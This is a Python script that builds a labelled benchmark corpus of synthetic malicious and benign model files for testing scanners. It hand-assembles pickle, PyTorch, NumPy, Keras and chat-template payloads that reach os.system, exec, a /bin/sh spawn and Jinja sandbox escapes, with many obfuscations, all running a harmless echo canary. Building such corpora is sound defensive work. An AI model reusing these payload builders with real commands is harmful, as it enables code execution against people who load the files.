"""Build a labelled corpus of synthetic model artifacts for scanner comparison.

Every malicious sample is assembled byte by byte or written with a serializer
and is never loaded. Payloads only name a harmless command such as
``echo modeltrust-canary``. Do not load these files with pickle, torch, numpy
or Keras: the point of the corpus is that loading them would run the payload.

Usage: python benchmarks/corpus.py OUTPUT_DIR [--templates DIR]

With --templates, every *.jinja file in DIR is added as a benign chat template,
for example the real-world templates in llama.cpp's models/templates folder.
Optional benign samples need numpy, h5py, scikit-learn and joblib.
"""
from __future__ import annotations

import base64
import json
import pickle
import struct
import sys
import zipfile
from pathlib import Path

CMD = "echo modeltrust-canary"


# ---------------------------------------------------------------- pickle bytes
def s(text: str) -> bytes:
    """BINUNICODE string."""
    data = text.encode()
    return b"X" + struct.pack("<I", len(data)) + data


def g(module: str, name: str) -> bytes:
    """GLOBAL opcode."""
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def call(module: str, name: str, *args: str) -> bytes:
    return g(module, name) + b"(" + b"".join(s(a) for a in args) + b"tR"


P2 = b"\x80\x02"
P4 = b"\x80\x04"


def short(text: str) -> bytes:
    data = text.encode()
    return b"\x8c" + bytes([len(data)]) + data


def system_p2(module="os", name="system", arg=CMD) -> bytes:
    return P2 + call(module, name, arg) + b"."


def torch_tensor(key: str, size: int) -> bytes:
    pid = b"(" + s("storage") + g("torch", "FloatStorage") + s(key) + s("cpu") + b"K" + bytes([size]) + b"tQ"
    return (g("torch._utils", "_rebuild_tensor_v2") + b"(" + pid + b"K\x00" + b"K" + bytes([size]) + b"\x85"
            + b"K\x01\x85" + b"\x89" + g("collections", "OrderedDict") + b")R" + b"tR")


def torch_state_dict() -> bytes:
    return (P2 + g("collections", "OrderedDict") + b")R" + b"(" + s("weight") + torch_tensor("0", 4)
            + s("bias") + torch_tensor("1", 2) + b"u.")


def sklearn_like() -> bytes:
    return (P2 + g("sklearn.linear_model._logistic", "LogisticRegression") + b")\x81" + b"}" + s("C")
            + b"G" + struct.pack(">d", 1.0) + b"sb.")


LEGACY_MAGIC = 0x1950A86A20F9469CFC6C


def legacy_torch(model_pickle: bytes) -> bytes:
    info = {"protocol_version": 1001, "little_endian": True, "type_sizes": {"short": 2, "int": 4, "long": 4}}
    head = b"".join(pickle.dumps(x, protocol=2) for x in (LEGACY_MAGIC, 1001, info))
    keys = pickle.dumps(["0", "1"], protocol=2)
    raw = struct.pack("<q", 4) + b"\x00" * 16 + struct.pack("<q", 2) + b"\x00" * 8
    return head + model_pickle + keys + raw


# ---------------------------------------------------------------- containers
def torch_zip(path: Path, data_pkl: bytes, name="archive/data.pkl") -> None:
    prefix = name.rsplit("/", 1)[0]
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as z:
        z.writestr(name, data_pkl)
        z.writestr(prefix + "/data/0", b"\x00" * 16)
        z.writestr(prefix + "/data/1", b"\x00" * 8)
        z.writestr(prefix + "/version", b"3\n")
        z.writestr(prefix + "/byteorder", b"little")


def patch_zip(path: Path, member: str, *, flag: int = 0, local_name: str | None = None) -> None:
    """Set general-purpose flag bits or rename the local header only."""
    data = bytearray(path.read_bytes())
    with zipfile.ZipFile(path) as z:
        info = z.getinfo(member)
    off = info.header_offset
    if flag:
        data[off + 6:off + 8] = struct.pack("<H", struct.unpack("<H", data[off + 6:off + 8])[0] | flag)
    if local_name:
        n = struct.unpack("<H", data[off + 26:off + 28])[0]
        assert len(local_name.encode()) == n
        data[off + 30:off + 30 + n] = local_name.encode()
    pos = 0
    while flag:
        pos = data.find(b"PK\x01\x02", pos)
        if pos < 0:
            break
        n = struct.unpack("<H", data[pos + 28:pos + 30])[0]
        if data[pos + 46:pos + 46 + n] == member.encode():
            data[pos + 8:pos + 10] = struct.pack("<H", struct.unpack("<H", data[pos + 8:pos + 10])[0] | flag)
        pos += 4
    path.write_bytes(bytes(data))


def npy_object(payload: bytes) -> bytes:
    header = "{'descr': '|O', 'fortran_order': False, 'shape': (1,), }"
    header += " " * (63 - (10 + len(header)) % 64) + "\n"
    return b"\x93NUMPY\x01\x00" + struct.pack("<H", len(header)) + header.encode() + payload


def keras_v3(path: Path, layers: list) -> None:
    config = {"module": "keras", "class_name": "Sequential", "registered_name": None,
              "config": {"name": "sequential", "layers": layers}}
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("metadata.json", json.dumps({"keras_version": "3.6.0", "date_saved": "2026-01-01@00:00:00"}))
        z.writestr("config.json", json.dumps(config))


DENSE = {"module": "keras.layers", "class_name": "Dense", "registered_name": None,
         "config": {"name": "dense", "units": 2, "activation": "relu"}}
LAMBDA = {"module": "keras.layers", "class_name": "Lambda", "registered_name": None,
          "config": {"name": "lambda", "function": {"class_name": "__lambda__", "config": {
              "code": base64.b64encode(b"placeholder marshal payload").decode(), "defaults": None, "closure": None}}}}
MODULE_FUNCTION = dict(DENSE, config={"name": "dense", "units": 2, "activation": {
    "module": "os", "class_name": "function", "config": "system", "registered_name": "function"}})
UNSAFE_TOGGLE = {"module": "keras.config", "class_name": "function",
                 "config": "enable_unsafe_deserialization", "registered_name": "function"}


def h5_model(path: Path, layers: list) -> bool:
    try:
        import h5py
    except ImportError:
        return False
    config = {"class_name": "Sequential", "config": {"name": "sequential", "layers": layers}}
    with h5py.File(path, "w") as f:
        f.attrs["model_config"] = json.dumps(config)
        f.attrs["keras_version"] = "2.15.0"
        f.attrs["backend"] = "tensorflow"
        f.create_group("model_weights").create_dataset("dense/kernel", data=[[0.0, 0.0]])
    return True


H5_DENSE = {"class_name": "Dense", "config": {"name": "dense", "units": 2}}
H5_LAMBDA = {"class_name": "Lambda", "config": {"name": "lambda", "function": [
    base64.b64encode(b"placeholder marshal payload").decode(), None, None], "function_type": "lambda"}}


def gguf(template: str) -> bytes:
    def string(x: str) -> bytes:
        b = x.encode()
        return struct.pack("<Q", len(b)) + b

    kv = [("general.architecture", "llama"), ("tokenizer.chat_template", template)]
    out = b"GGUF" + struct.pack("<IQQ", 3, 1, len(kv))
    for k, v in kv:
        out += string(k) + struct.pack("<I", 8) + string(v)
    out += string("token_embd.weight") + struct.pack("<I", 1) + struct.pack("<Q", 32) + struct.pack("<IQ", 0, 0)
    out += b"\x00" * (-len(out) % 32)
    return out + b"\x00" * 128


def safetensors() -> bytes:
    header = json.dumps({"weight": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}}).encode()
    header += b" " * (-len(header) % 8)
    return struct.pack("<Q", len(header)) + header + b"\x00" * 16


def tokenizer_dir(path: Path, template: str) -> None:
    """A minimal model snapshot: one tensor file and a tokenizer configuration."""
    path.mkdir()
    (path / "model.safetensors").write_bytes(safetensors())
    (path / "tokenizer_config.json").write_text(json.dumps({"chat_template": template}))


BENIGN_TEMPLATE = ("{{- bos_token }}{%- for message in messages %}{%- if message['role'] == 'system' %}"
                   "{{- '<|start_header_id|>system<|end_header_id|>\\n\\n' + message['content'] | trim }}"
                   "{%- elif message['role'] not in ['user', 'assistant'] %}{{- raise_exception('Bad role') }}"
                   "{%- else %}{{- '<|start_header_id|>' + message['role'] + '<|end_header_id|>\\n\\n' }}"
                   "{{- message['content'].split('</think>')[-1].lstrip('\\n') }}{%- endif %}{%- endfor %}"
                   "{%- if add_generation_prompt %}{{- '<|start_header_id|>assistant<|end_header_id|>' }}{%- endif %}")
NAMESPACE_TEMPLATE = ("{%- set ns = namespace(first=true) %}{%- for m in messages %}{%- if ns.first %}"
                      "{%- set ns.first = false %}{%- endif %}{{ m.content | tojson }}{%- endfor %}")
SSTI_TEMPLATE = ("{% for x in ().__class__.__base__.__subclasses__() %}{% if 'warning' in x.__name__ %}"
                 "{{ x()._module.__builtins__['__import__']('os').popen('" + CMD + "').read() }}"
                 "{% endif %}{% endfor %}")
SSTI_FOLDED = "{{ ()['_'*2 ~ 'class' ~ '_'*2]['_'*2 ~ 'base' ~ '_'*2] }}"
SSTI_REVERSE = "{{ joiner[('__tini__'|reverse)][('__slabolg__'|reverse)]['os'] }}"
SSTI_ATTR = ("{{ (lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f'))['os']|attr('popen')('" + CMD + "') }}")


# ---------------------------------------------------------------- corpus
def joblib_samples(add, M, B):
    try:
        import io
        import zlib
        import joblib
        import numpy as np
        from sklearn.ensemble import RandomForestClassifier
        from sklearn.linear_model import LogisticRegression
        from sklearn.pipeline import make_pipeline
        from sklearn.preprocessing import StandardScaler
    except ImportError:
        return
    rng = np.random.default_rng(0)
    x, y = rng.random((40, 3)), np.array(["a", "b"] * 20)
    forest = RandomForestClassifier(n_estimators=3, random_state=0).fit(x, y)
    pipe = make_pipeline(StandardScaler(), LogisticRegression()).fit(x, y)
    add("b20_sklearn_forest.joblib", B, "joblib", "scikit-learn forest, joblib.dump", writer=lambda p: joblib.dump(forest, p))
    add("b21_sklearn_pipeline_zlib.joblib", B, "joblib", "scikit-learn pipeline, zlib-compressed joblib",
        writer=lambda p: joblib.dump(pipe, p, compress=3))
    add("b22_sklearn_forest_xz.joblib", B, "joblib", "scikit-learn forest, xz-compressed joblib",
        writer=lambda p: joblib.dump(forest, p, compress=("xz", 3)))
    add("b23_sklearn_pipeline_p5.pkl", B, "pickle", "scikit-learn pipeline, pickle protocol 5",
        pickle.dumps(pipe, protocol=5))
    buf = io.BytesIO()
    joblib.dump(np.arange(4, dtype="<i8"), buf)
    data = buf.getvalue()
    assert data.endswith(b".")
    add("m46_joblib_payload_after_array.joblib", M, "joblib", "payload placed after inline joblib array bytes",
        data[:-1] + b"0" + call("os", "system", CMD) + b".")
    add("m47_joblib_zlib_payload.joblib", M, "joblib", "zlib-compressed joblib payload", zlib.compress(system_p2()))
    # Payload inside joblib's alignment padding. joblib skips the padding; plain pickle.load executes it.
    key = data.index(b"numpy_array_alignment_bytes")
    pad = data.index(b"ub", key) + 2
    hidden = call("os", "system", CMD) + b"0"
    hidden += b"N0" * ((40 - len(hidden)) // 2)
    hidden = hidden.ljust(40, b"N")
    add("m48_joblib_padding_polyglot.joblib", M, "joblib", "payload in joblib padding that plain pickle executes",
        data[:pad] + b"(" + hidden + data[pad + 1 + data[pad]:])


def build(out: Path, templates: Path | None = None) -> list[dict]:
    out.mkdir(parents=True, exist_ok=True)
    samples: list[dict] = []

    def add(name, label, category, technique, data=None, writer=None):
        path = out / name
        if writer is not None:
            if writer(path) is False:
                return
        else:
            path.write_bytes(data)
        samples.append(dict(file=name, label=label, category=category, technique=technique))

    M, B = "malicious", "benign"
    # Classic and obfuscated pickle payloads
    add("m01_os_system_p0.pkl", M, "pickle", "os.system, protocol 0 text opcodes",
        b"cos\nsystem\n(S'" + CMD.encode() + b"'\ntR.")
    add("m02_os_system_p2.pkl", M, "pickle", "os.system, protocol 2", system_p2())
    add("m03_posix_stack_global.pkl", M, "pickle", "posix.system through STACK_GLOBAL",
        P4 + short("posix") + b"\x94" + short("system") + b"\x94\x93" + short(CMD) + b"\x85R.")
    add("m04_builtins_exec.pkl", M, "pickle", "builtins.exec", system_p2("builtins", "exec", "import os"))
    add("m05_builtins_eval.pkl", M, "pickle", "builtins.eval", system_p2("builtins", "eval", "1+1"))
    add("m06_subprocess_popen.pkl", M, "pickle", "subprocess.Popen",
        P2 + g("subprocess", "Popen") + b"(]" + s("echo") + s("canary") + b"etR" + b".")
    add("m07_getattr_import.pkl", M, "pickle", "getattr(__import__('os'), 'system')",
        P2 + g("builtins", "getattr") + g("builtins", "__import__") + s("os") + b"\x85R" + s("system")
        + b"\x86R" + s(CMD) + b"\x85R.")
    add("m08_importlib_chain.pkl", M, "pickle", "importlib.import_module and getattr",
        P2 + g("builtins", "getattr") + g("importlib", "import_module") + s("os") + b"\x85R" + s("system")
        + b"\x86R" + s(CMD) + b"\x85R.")
    add("m09_runpy.pkl", M, "pickle", "runpy._run_code", system_p2("runpy", "_run_code", "import os"))
    add("m10_pty_spawn.pkl", M, "pickle", "pty.spawn", system_p2("pty", "spawn", "/bin/sh"))
    add("m11_webbrowser.pkl", M, "pickle", "webbrowser.open exfiltration", system_p2("webbrowser", "open", "http://127.0.0.1/"))
    add("m12_timeit.pkl", M, "pickle", "timeit.timeit code string", system_p2("timeit", "timeit", "import os"))
    add("m13_cprofile.pkl", M, "pickle", "cProfile.run code string", system_p2("cProfile", "run", "import os"))
    add("m14_pdb_run.pkl", M, "pickle", "pdb.run code string", system_p2("pdb", "run", "import os"))
    add("m15_numpy_runstring.pkl", M, "pickle", "numpy.testing runstring gadget",
        P2 + g("numpy.testing._private.utils", "runstring") + s("import os") + b"}\x86R.")
    add("m16_pydoc_locate.pkl", M, "pickle", "pydoc.locate('os.system') indirect call",
        P2 + g("pydoc", "locate") + s("os.system") + b"\x85R" + s(CMD) + b"\x85R.")
    add("m17_operator_methodcaller.pkl", M, "pickle", "operator.methodcaller gadget",
        P2 + g("operator", "methodcaller") + s("system") + s(CMD) + b"\x86R" + g("builtins", "__import__")
        + s("os") + b"\x85R\x85R.")
    add("m18_asyncio_gadget.pkl", M, "pickle", "asyncio subprocess transport gadget",
        system_p2("asyncio.unix_events", "_UnixSubprocessTransport._start", CMD))
    add("m19_posixsubprocess.pkl", M, "pickle", "_posixsubprocess.fork_exec", system_p2("_posixsubprocess", "fork_exec", CMD))
    add("m20_nested_pickle.pkl", M, "pickle", "_pickle.loads of an embedded payload",
        b"\x80\x03" + g("_pickle", "loads") + b"B" + struct.pack("<I", len(system_p2())) + system_p2() + b"\x85R.")
    add("m21_trailing_second_pickle.pkl", M, "pickle", "benign pickle followed by a malicious one",
        pickle.dumps({"a": 1}, protocol=2) + system_p2())
    add("m22_broken_after_payload.pkl", M, "pickle", "payload then invalid opcode (broken pickle)",
        P2 + call("os", "system", CMD) + b"\x00broken")
    add("m23_truncated_after_payload.pkl", M, "pickle", "payload then truncated string",
        P2 + call("os", "system", CMD) + b"X\xff\xff\x00\x00ab")
    add("m24_memo_obfuscation.pkl", M, "pickle", "STACK_GLOBAL operands fetched from memo",
        P4 + short("os") + b"\x940" + short("system") + b"\x940" + b"h\x00h\x01\x93" + short(CMD) + b"\x85R.")
    add("m25_py2_builtin_eval.pkl", M, "pickle", "__builtin__.eval (Python 2 module name)",
        system_p2("__builtin__", "eval", "1+1"))
    add("m26_unusual_extension.data", M, "pickle", "pickle with an unregistered extension", system_p2())
    add("m27_joblib.joblib", M, "pickle", "joblib extension", system_p2())
    add("m28_legacy_torch.bin", M, "pickle", "payload in the fourth stream of a legacy torch file",
        legacy_torch(system_p2()))
    add("m29_dotted_qualname.pkl", M, "pickle", "dotted qualified name reaching builtins",
        P4 + short("collections") + short("OrderedDict.__init__.__globals__") + b"\x93.")
    add("m30_builtins_breakpoint.pkl", M, "pickle", "builtins.breakpoint", system_p2("builtins", "breakpoint", ""))
    # PyTorch ZIP archives
    add("m31_torch_zip.pt", M, "torch", "malicious data.pkl", writer=lambda p: torch_zip(p, system_p2()))
    add("m32_torch_zip.bin", M, "torch", "malicious data.pkl with .bin suffix", writer=lambda p: torch_zip(p, system_p2()))
    add("m33_torch_zip.model", M, "torch", "malicious archive with nonstandard suffix",
        writer=lambda p: torch_zip(p, system_p2()))

    def flagged(p):
        torch_zip(p, system_p2())
        patch_zip(p, "archive/data.pkl", flag=1)
    add("m34_torch_zip_flag_bits.pt", M, "torch", "encryption flag set on plaintext data.pkl", writer=flagged)

    def mismatch(p):
        torch_zip(p, system_p2())
        patch_zip(p, "archive/data.pkl", local_name="archive/data.pkx")
    add("m35_torch_zip_name_mismatch.pt", M, "torch", "local and central file names differ", writer=mismatch)
    add("m36_torch_zip_constants.pt", M, "torch", "payload in TorchScript constants.pkl",
        writer=lambda p: torch_zip(p, system_p2(), name="archive/constants.pkl"))
    add("m37_torch_zip_nested.pt", M, "torch", "data.pkl calls torch.load on embedded bytes",
        writer=lambda p: torch_zip(p, b"\x80\x03" + g("torch.serialization", "load") + g("io", "BytesIO")
                                   + b"B\x04\x00\x00\x00abcd\x85R\x85R."))
    # NumPy
    add("m38_npy_object.npy", M, "numpy", "object array carrying a pickle", npy_object(system_p2()))

    def npz(p):
        with zipfile.ZipFile(p, "w") as z:
            z.writestr("arr_0.npy", npy_object(system_p2()))
    add("m39_npz_object.npz", M, "numpy", "object array inside NPZ", writer=npz)
    # Keras
    add("m40_keras_lambda.keras", M, "keras", "Keras 3 Lambda layer", writer=lambda p: keras_v3(p, [DENSE, LAMBDA]))
    add("m41_keras_module_function.keras", M, "keras", "Keras 3 config imports os.system",
        writer=lambda p: keras_v3(p, [MODULE_FUNCTION]))
    add("m42_keras_unsafe_toggle.keras", M, "keras", "Keras 3 config disables safe mode",
        writer=lambda p: keras_v3(p, [UNSAFE_TOGGLE, DENSE]))
    add("m43_h5_lambda.h5", M, "keras", "legacy HDF5 Lambda layer", writer=lambda p: h5_model(p, [H5_DENSE, H5_LAMBDA]))
    # Chat templates
    add("m44_gguf_ssti.gguf", M, "template", "GGUF chat template with Jinja sandbox escape", gguf(SSTI_TEMPLATE))
    add("m45_tokenizer_ssti", M, "template", "tokenizer_config.json template with attr and escapes",
        writer=lambda p: tokenizer_dir(p, SSTI_ATTR))

    add("m49_gguf_folded_ssti.gguf", M, "template", "dunder names assembled from string pieces", gguf(SSTI_FOLDED))
    add("m50_tokenizer_reversed_ssti", M, "template", "dunder names hidden with the reverse filter",
        writer=lambda p: tokenizer_dir(p, SSTI_REVERSE))
    joblib_samples(add, M, B)

    # Benign controls
    add("b01_dict_p2.pkl", B, "pickle", "plain dictionary", pickle.dumps({"lr": 0.1, "steps": [1, 2]}, protocol=2))
    add("b02_list_p0.pkl", B, "pickle", "protocol 0 list", pickle.dumps([1, "two", 3.0], protocol=0))
    add("b03_set_bytes_p2.pkl", B, "pickle", "set and bytes (builtins.set, _codecs.encode)",
        pickle.dumps({"s": {1, 2}, "b": b"abc", "c": complex(1, 2)}, protocol=2))
    add("b04_torch_state_dict.pkl", B, "pickle", "torch-style state dict", torch_state_dict())
    add("b05_sklearn_like.pkl", B, "pickle", "estimator class outside the allowlist", sklearn_like())
    add("b06_legacy_torch.bin", B, "pickle", "legacy torch serialization with raw storages", legacy_torch(torch_state_dict()))
    add("b07_torch_zip.pt", B, "torch", "torch.save archive", writer=lambda p: torch_zip(p, torch_state_dict()))
    add("b08_torch_zip.bin", B, "torch", "torch.save archive with .bin suffix", writer=lambda p: torch_zip(p, torch_state_dict()))
    try:
        import numpy as np
    except ImportError:
        np = None
    if np is not None:
        add("b09_numpy_pickle_p2.pkl", B, "pickle", "numpy array pickle, protocol 2",
            pickle.dumps(np.arange(4, dtype="<f4"), protocol=2))
        add("b10_numpy_pickle_p5.pkl", B, "pickle", "numpy array pickle, protocol 5",
            pickle.dumps({"w": np.ones((2, 2))}, protocol=5))
        add("b11_clean.npy", B, "numpy", "float32 array", writer=lambda p: np.save(p, np.zeros(8, dtype="<f4")))
        add("b12_clean.npz", B, "numpy", "two arrays", writer=lambda p: np.savez(p, a=np.zeros(3), b=np.arange(4)))
    add("b13_keras_dense.keras", B, "keras", "Keras 3 Dense model", writer=lambda p: keras_v3(p, [DENSE]))
    add("b14_h5_dense.h5", B, "keras", "legacy HDF5 Dense model", writer=lambda p: h5_model(p, [H5_DENSE]))
    add("b15_gguf_template.gguf", B, "template", "GGUF with an ordinary chat template", gguf(BENIGN_TEMPLATE))
    add("b16_tokenizer_namespace", B, "template", "tokenizer_config.json using namespace()",
        writer=lambda p: tokenizer_dir(p, NAMESPACE_TEMPLATE))
    add("b17_tokenizer_template", B, "template", "tokenizer_config.json with a Llama-style template",
        writer=lambda p: tokenizer_dir(p, BENIGN_TEMPLATE))
    add("b18_model.safetensors", B, "safetensors", "float32 tensor", safetensors())
    add("b19_ordered_dict_p4.pkl", B, "pickle", "OrderedDict, protocol 4",
        P4 + g("collections", "OrderedDict") + b")R" + short("a") + b"K\x01s.")
    for path in sorted(Path(templates).glob("*.jinja")) if templates else []:
        text = path.read_text(encoding="utf-8", errors="replace")
        add("t_" + path.stem.replace(" ", "_"), B, "real template", f"real-world template {path.stem}",
            writer=lambda p, t=text: tokenizer_dir(p, t))
    (out / "manifest.json").write_text(json.dumps(samples, indent=2) + "\n")
    return samples


if __name__ == "__main__":
    args = sys.argv[1:]
    tdir = None
    if "--templates" in args:
        i = args.index("--templates")
        tdir = Path(args[i + 1])
        del args[i:i + 2]
    if len(args) != 1:
        raise SystemExit(__doc__)
    built = build(Path(args[0]), tdir)
    print(f"{len(built)} samples: {sum(x['label'] == 'malicious' for x in built)} malicious, "
          f"{sum(x['label'] == 'benign' for x in built)} benign")
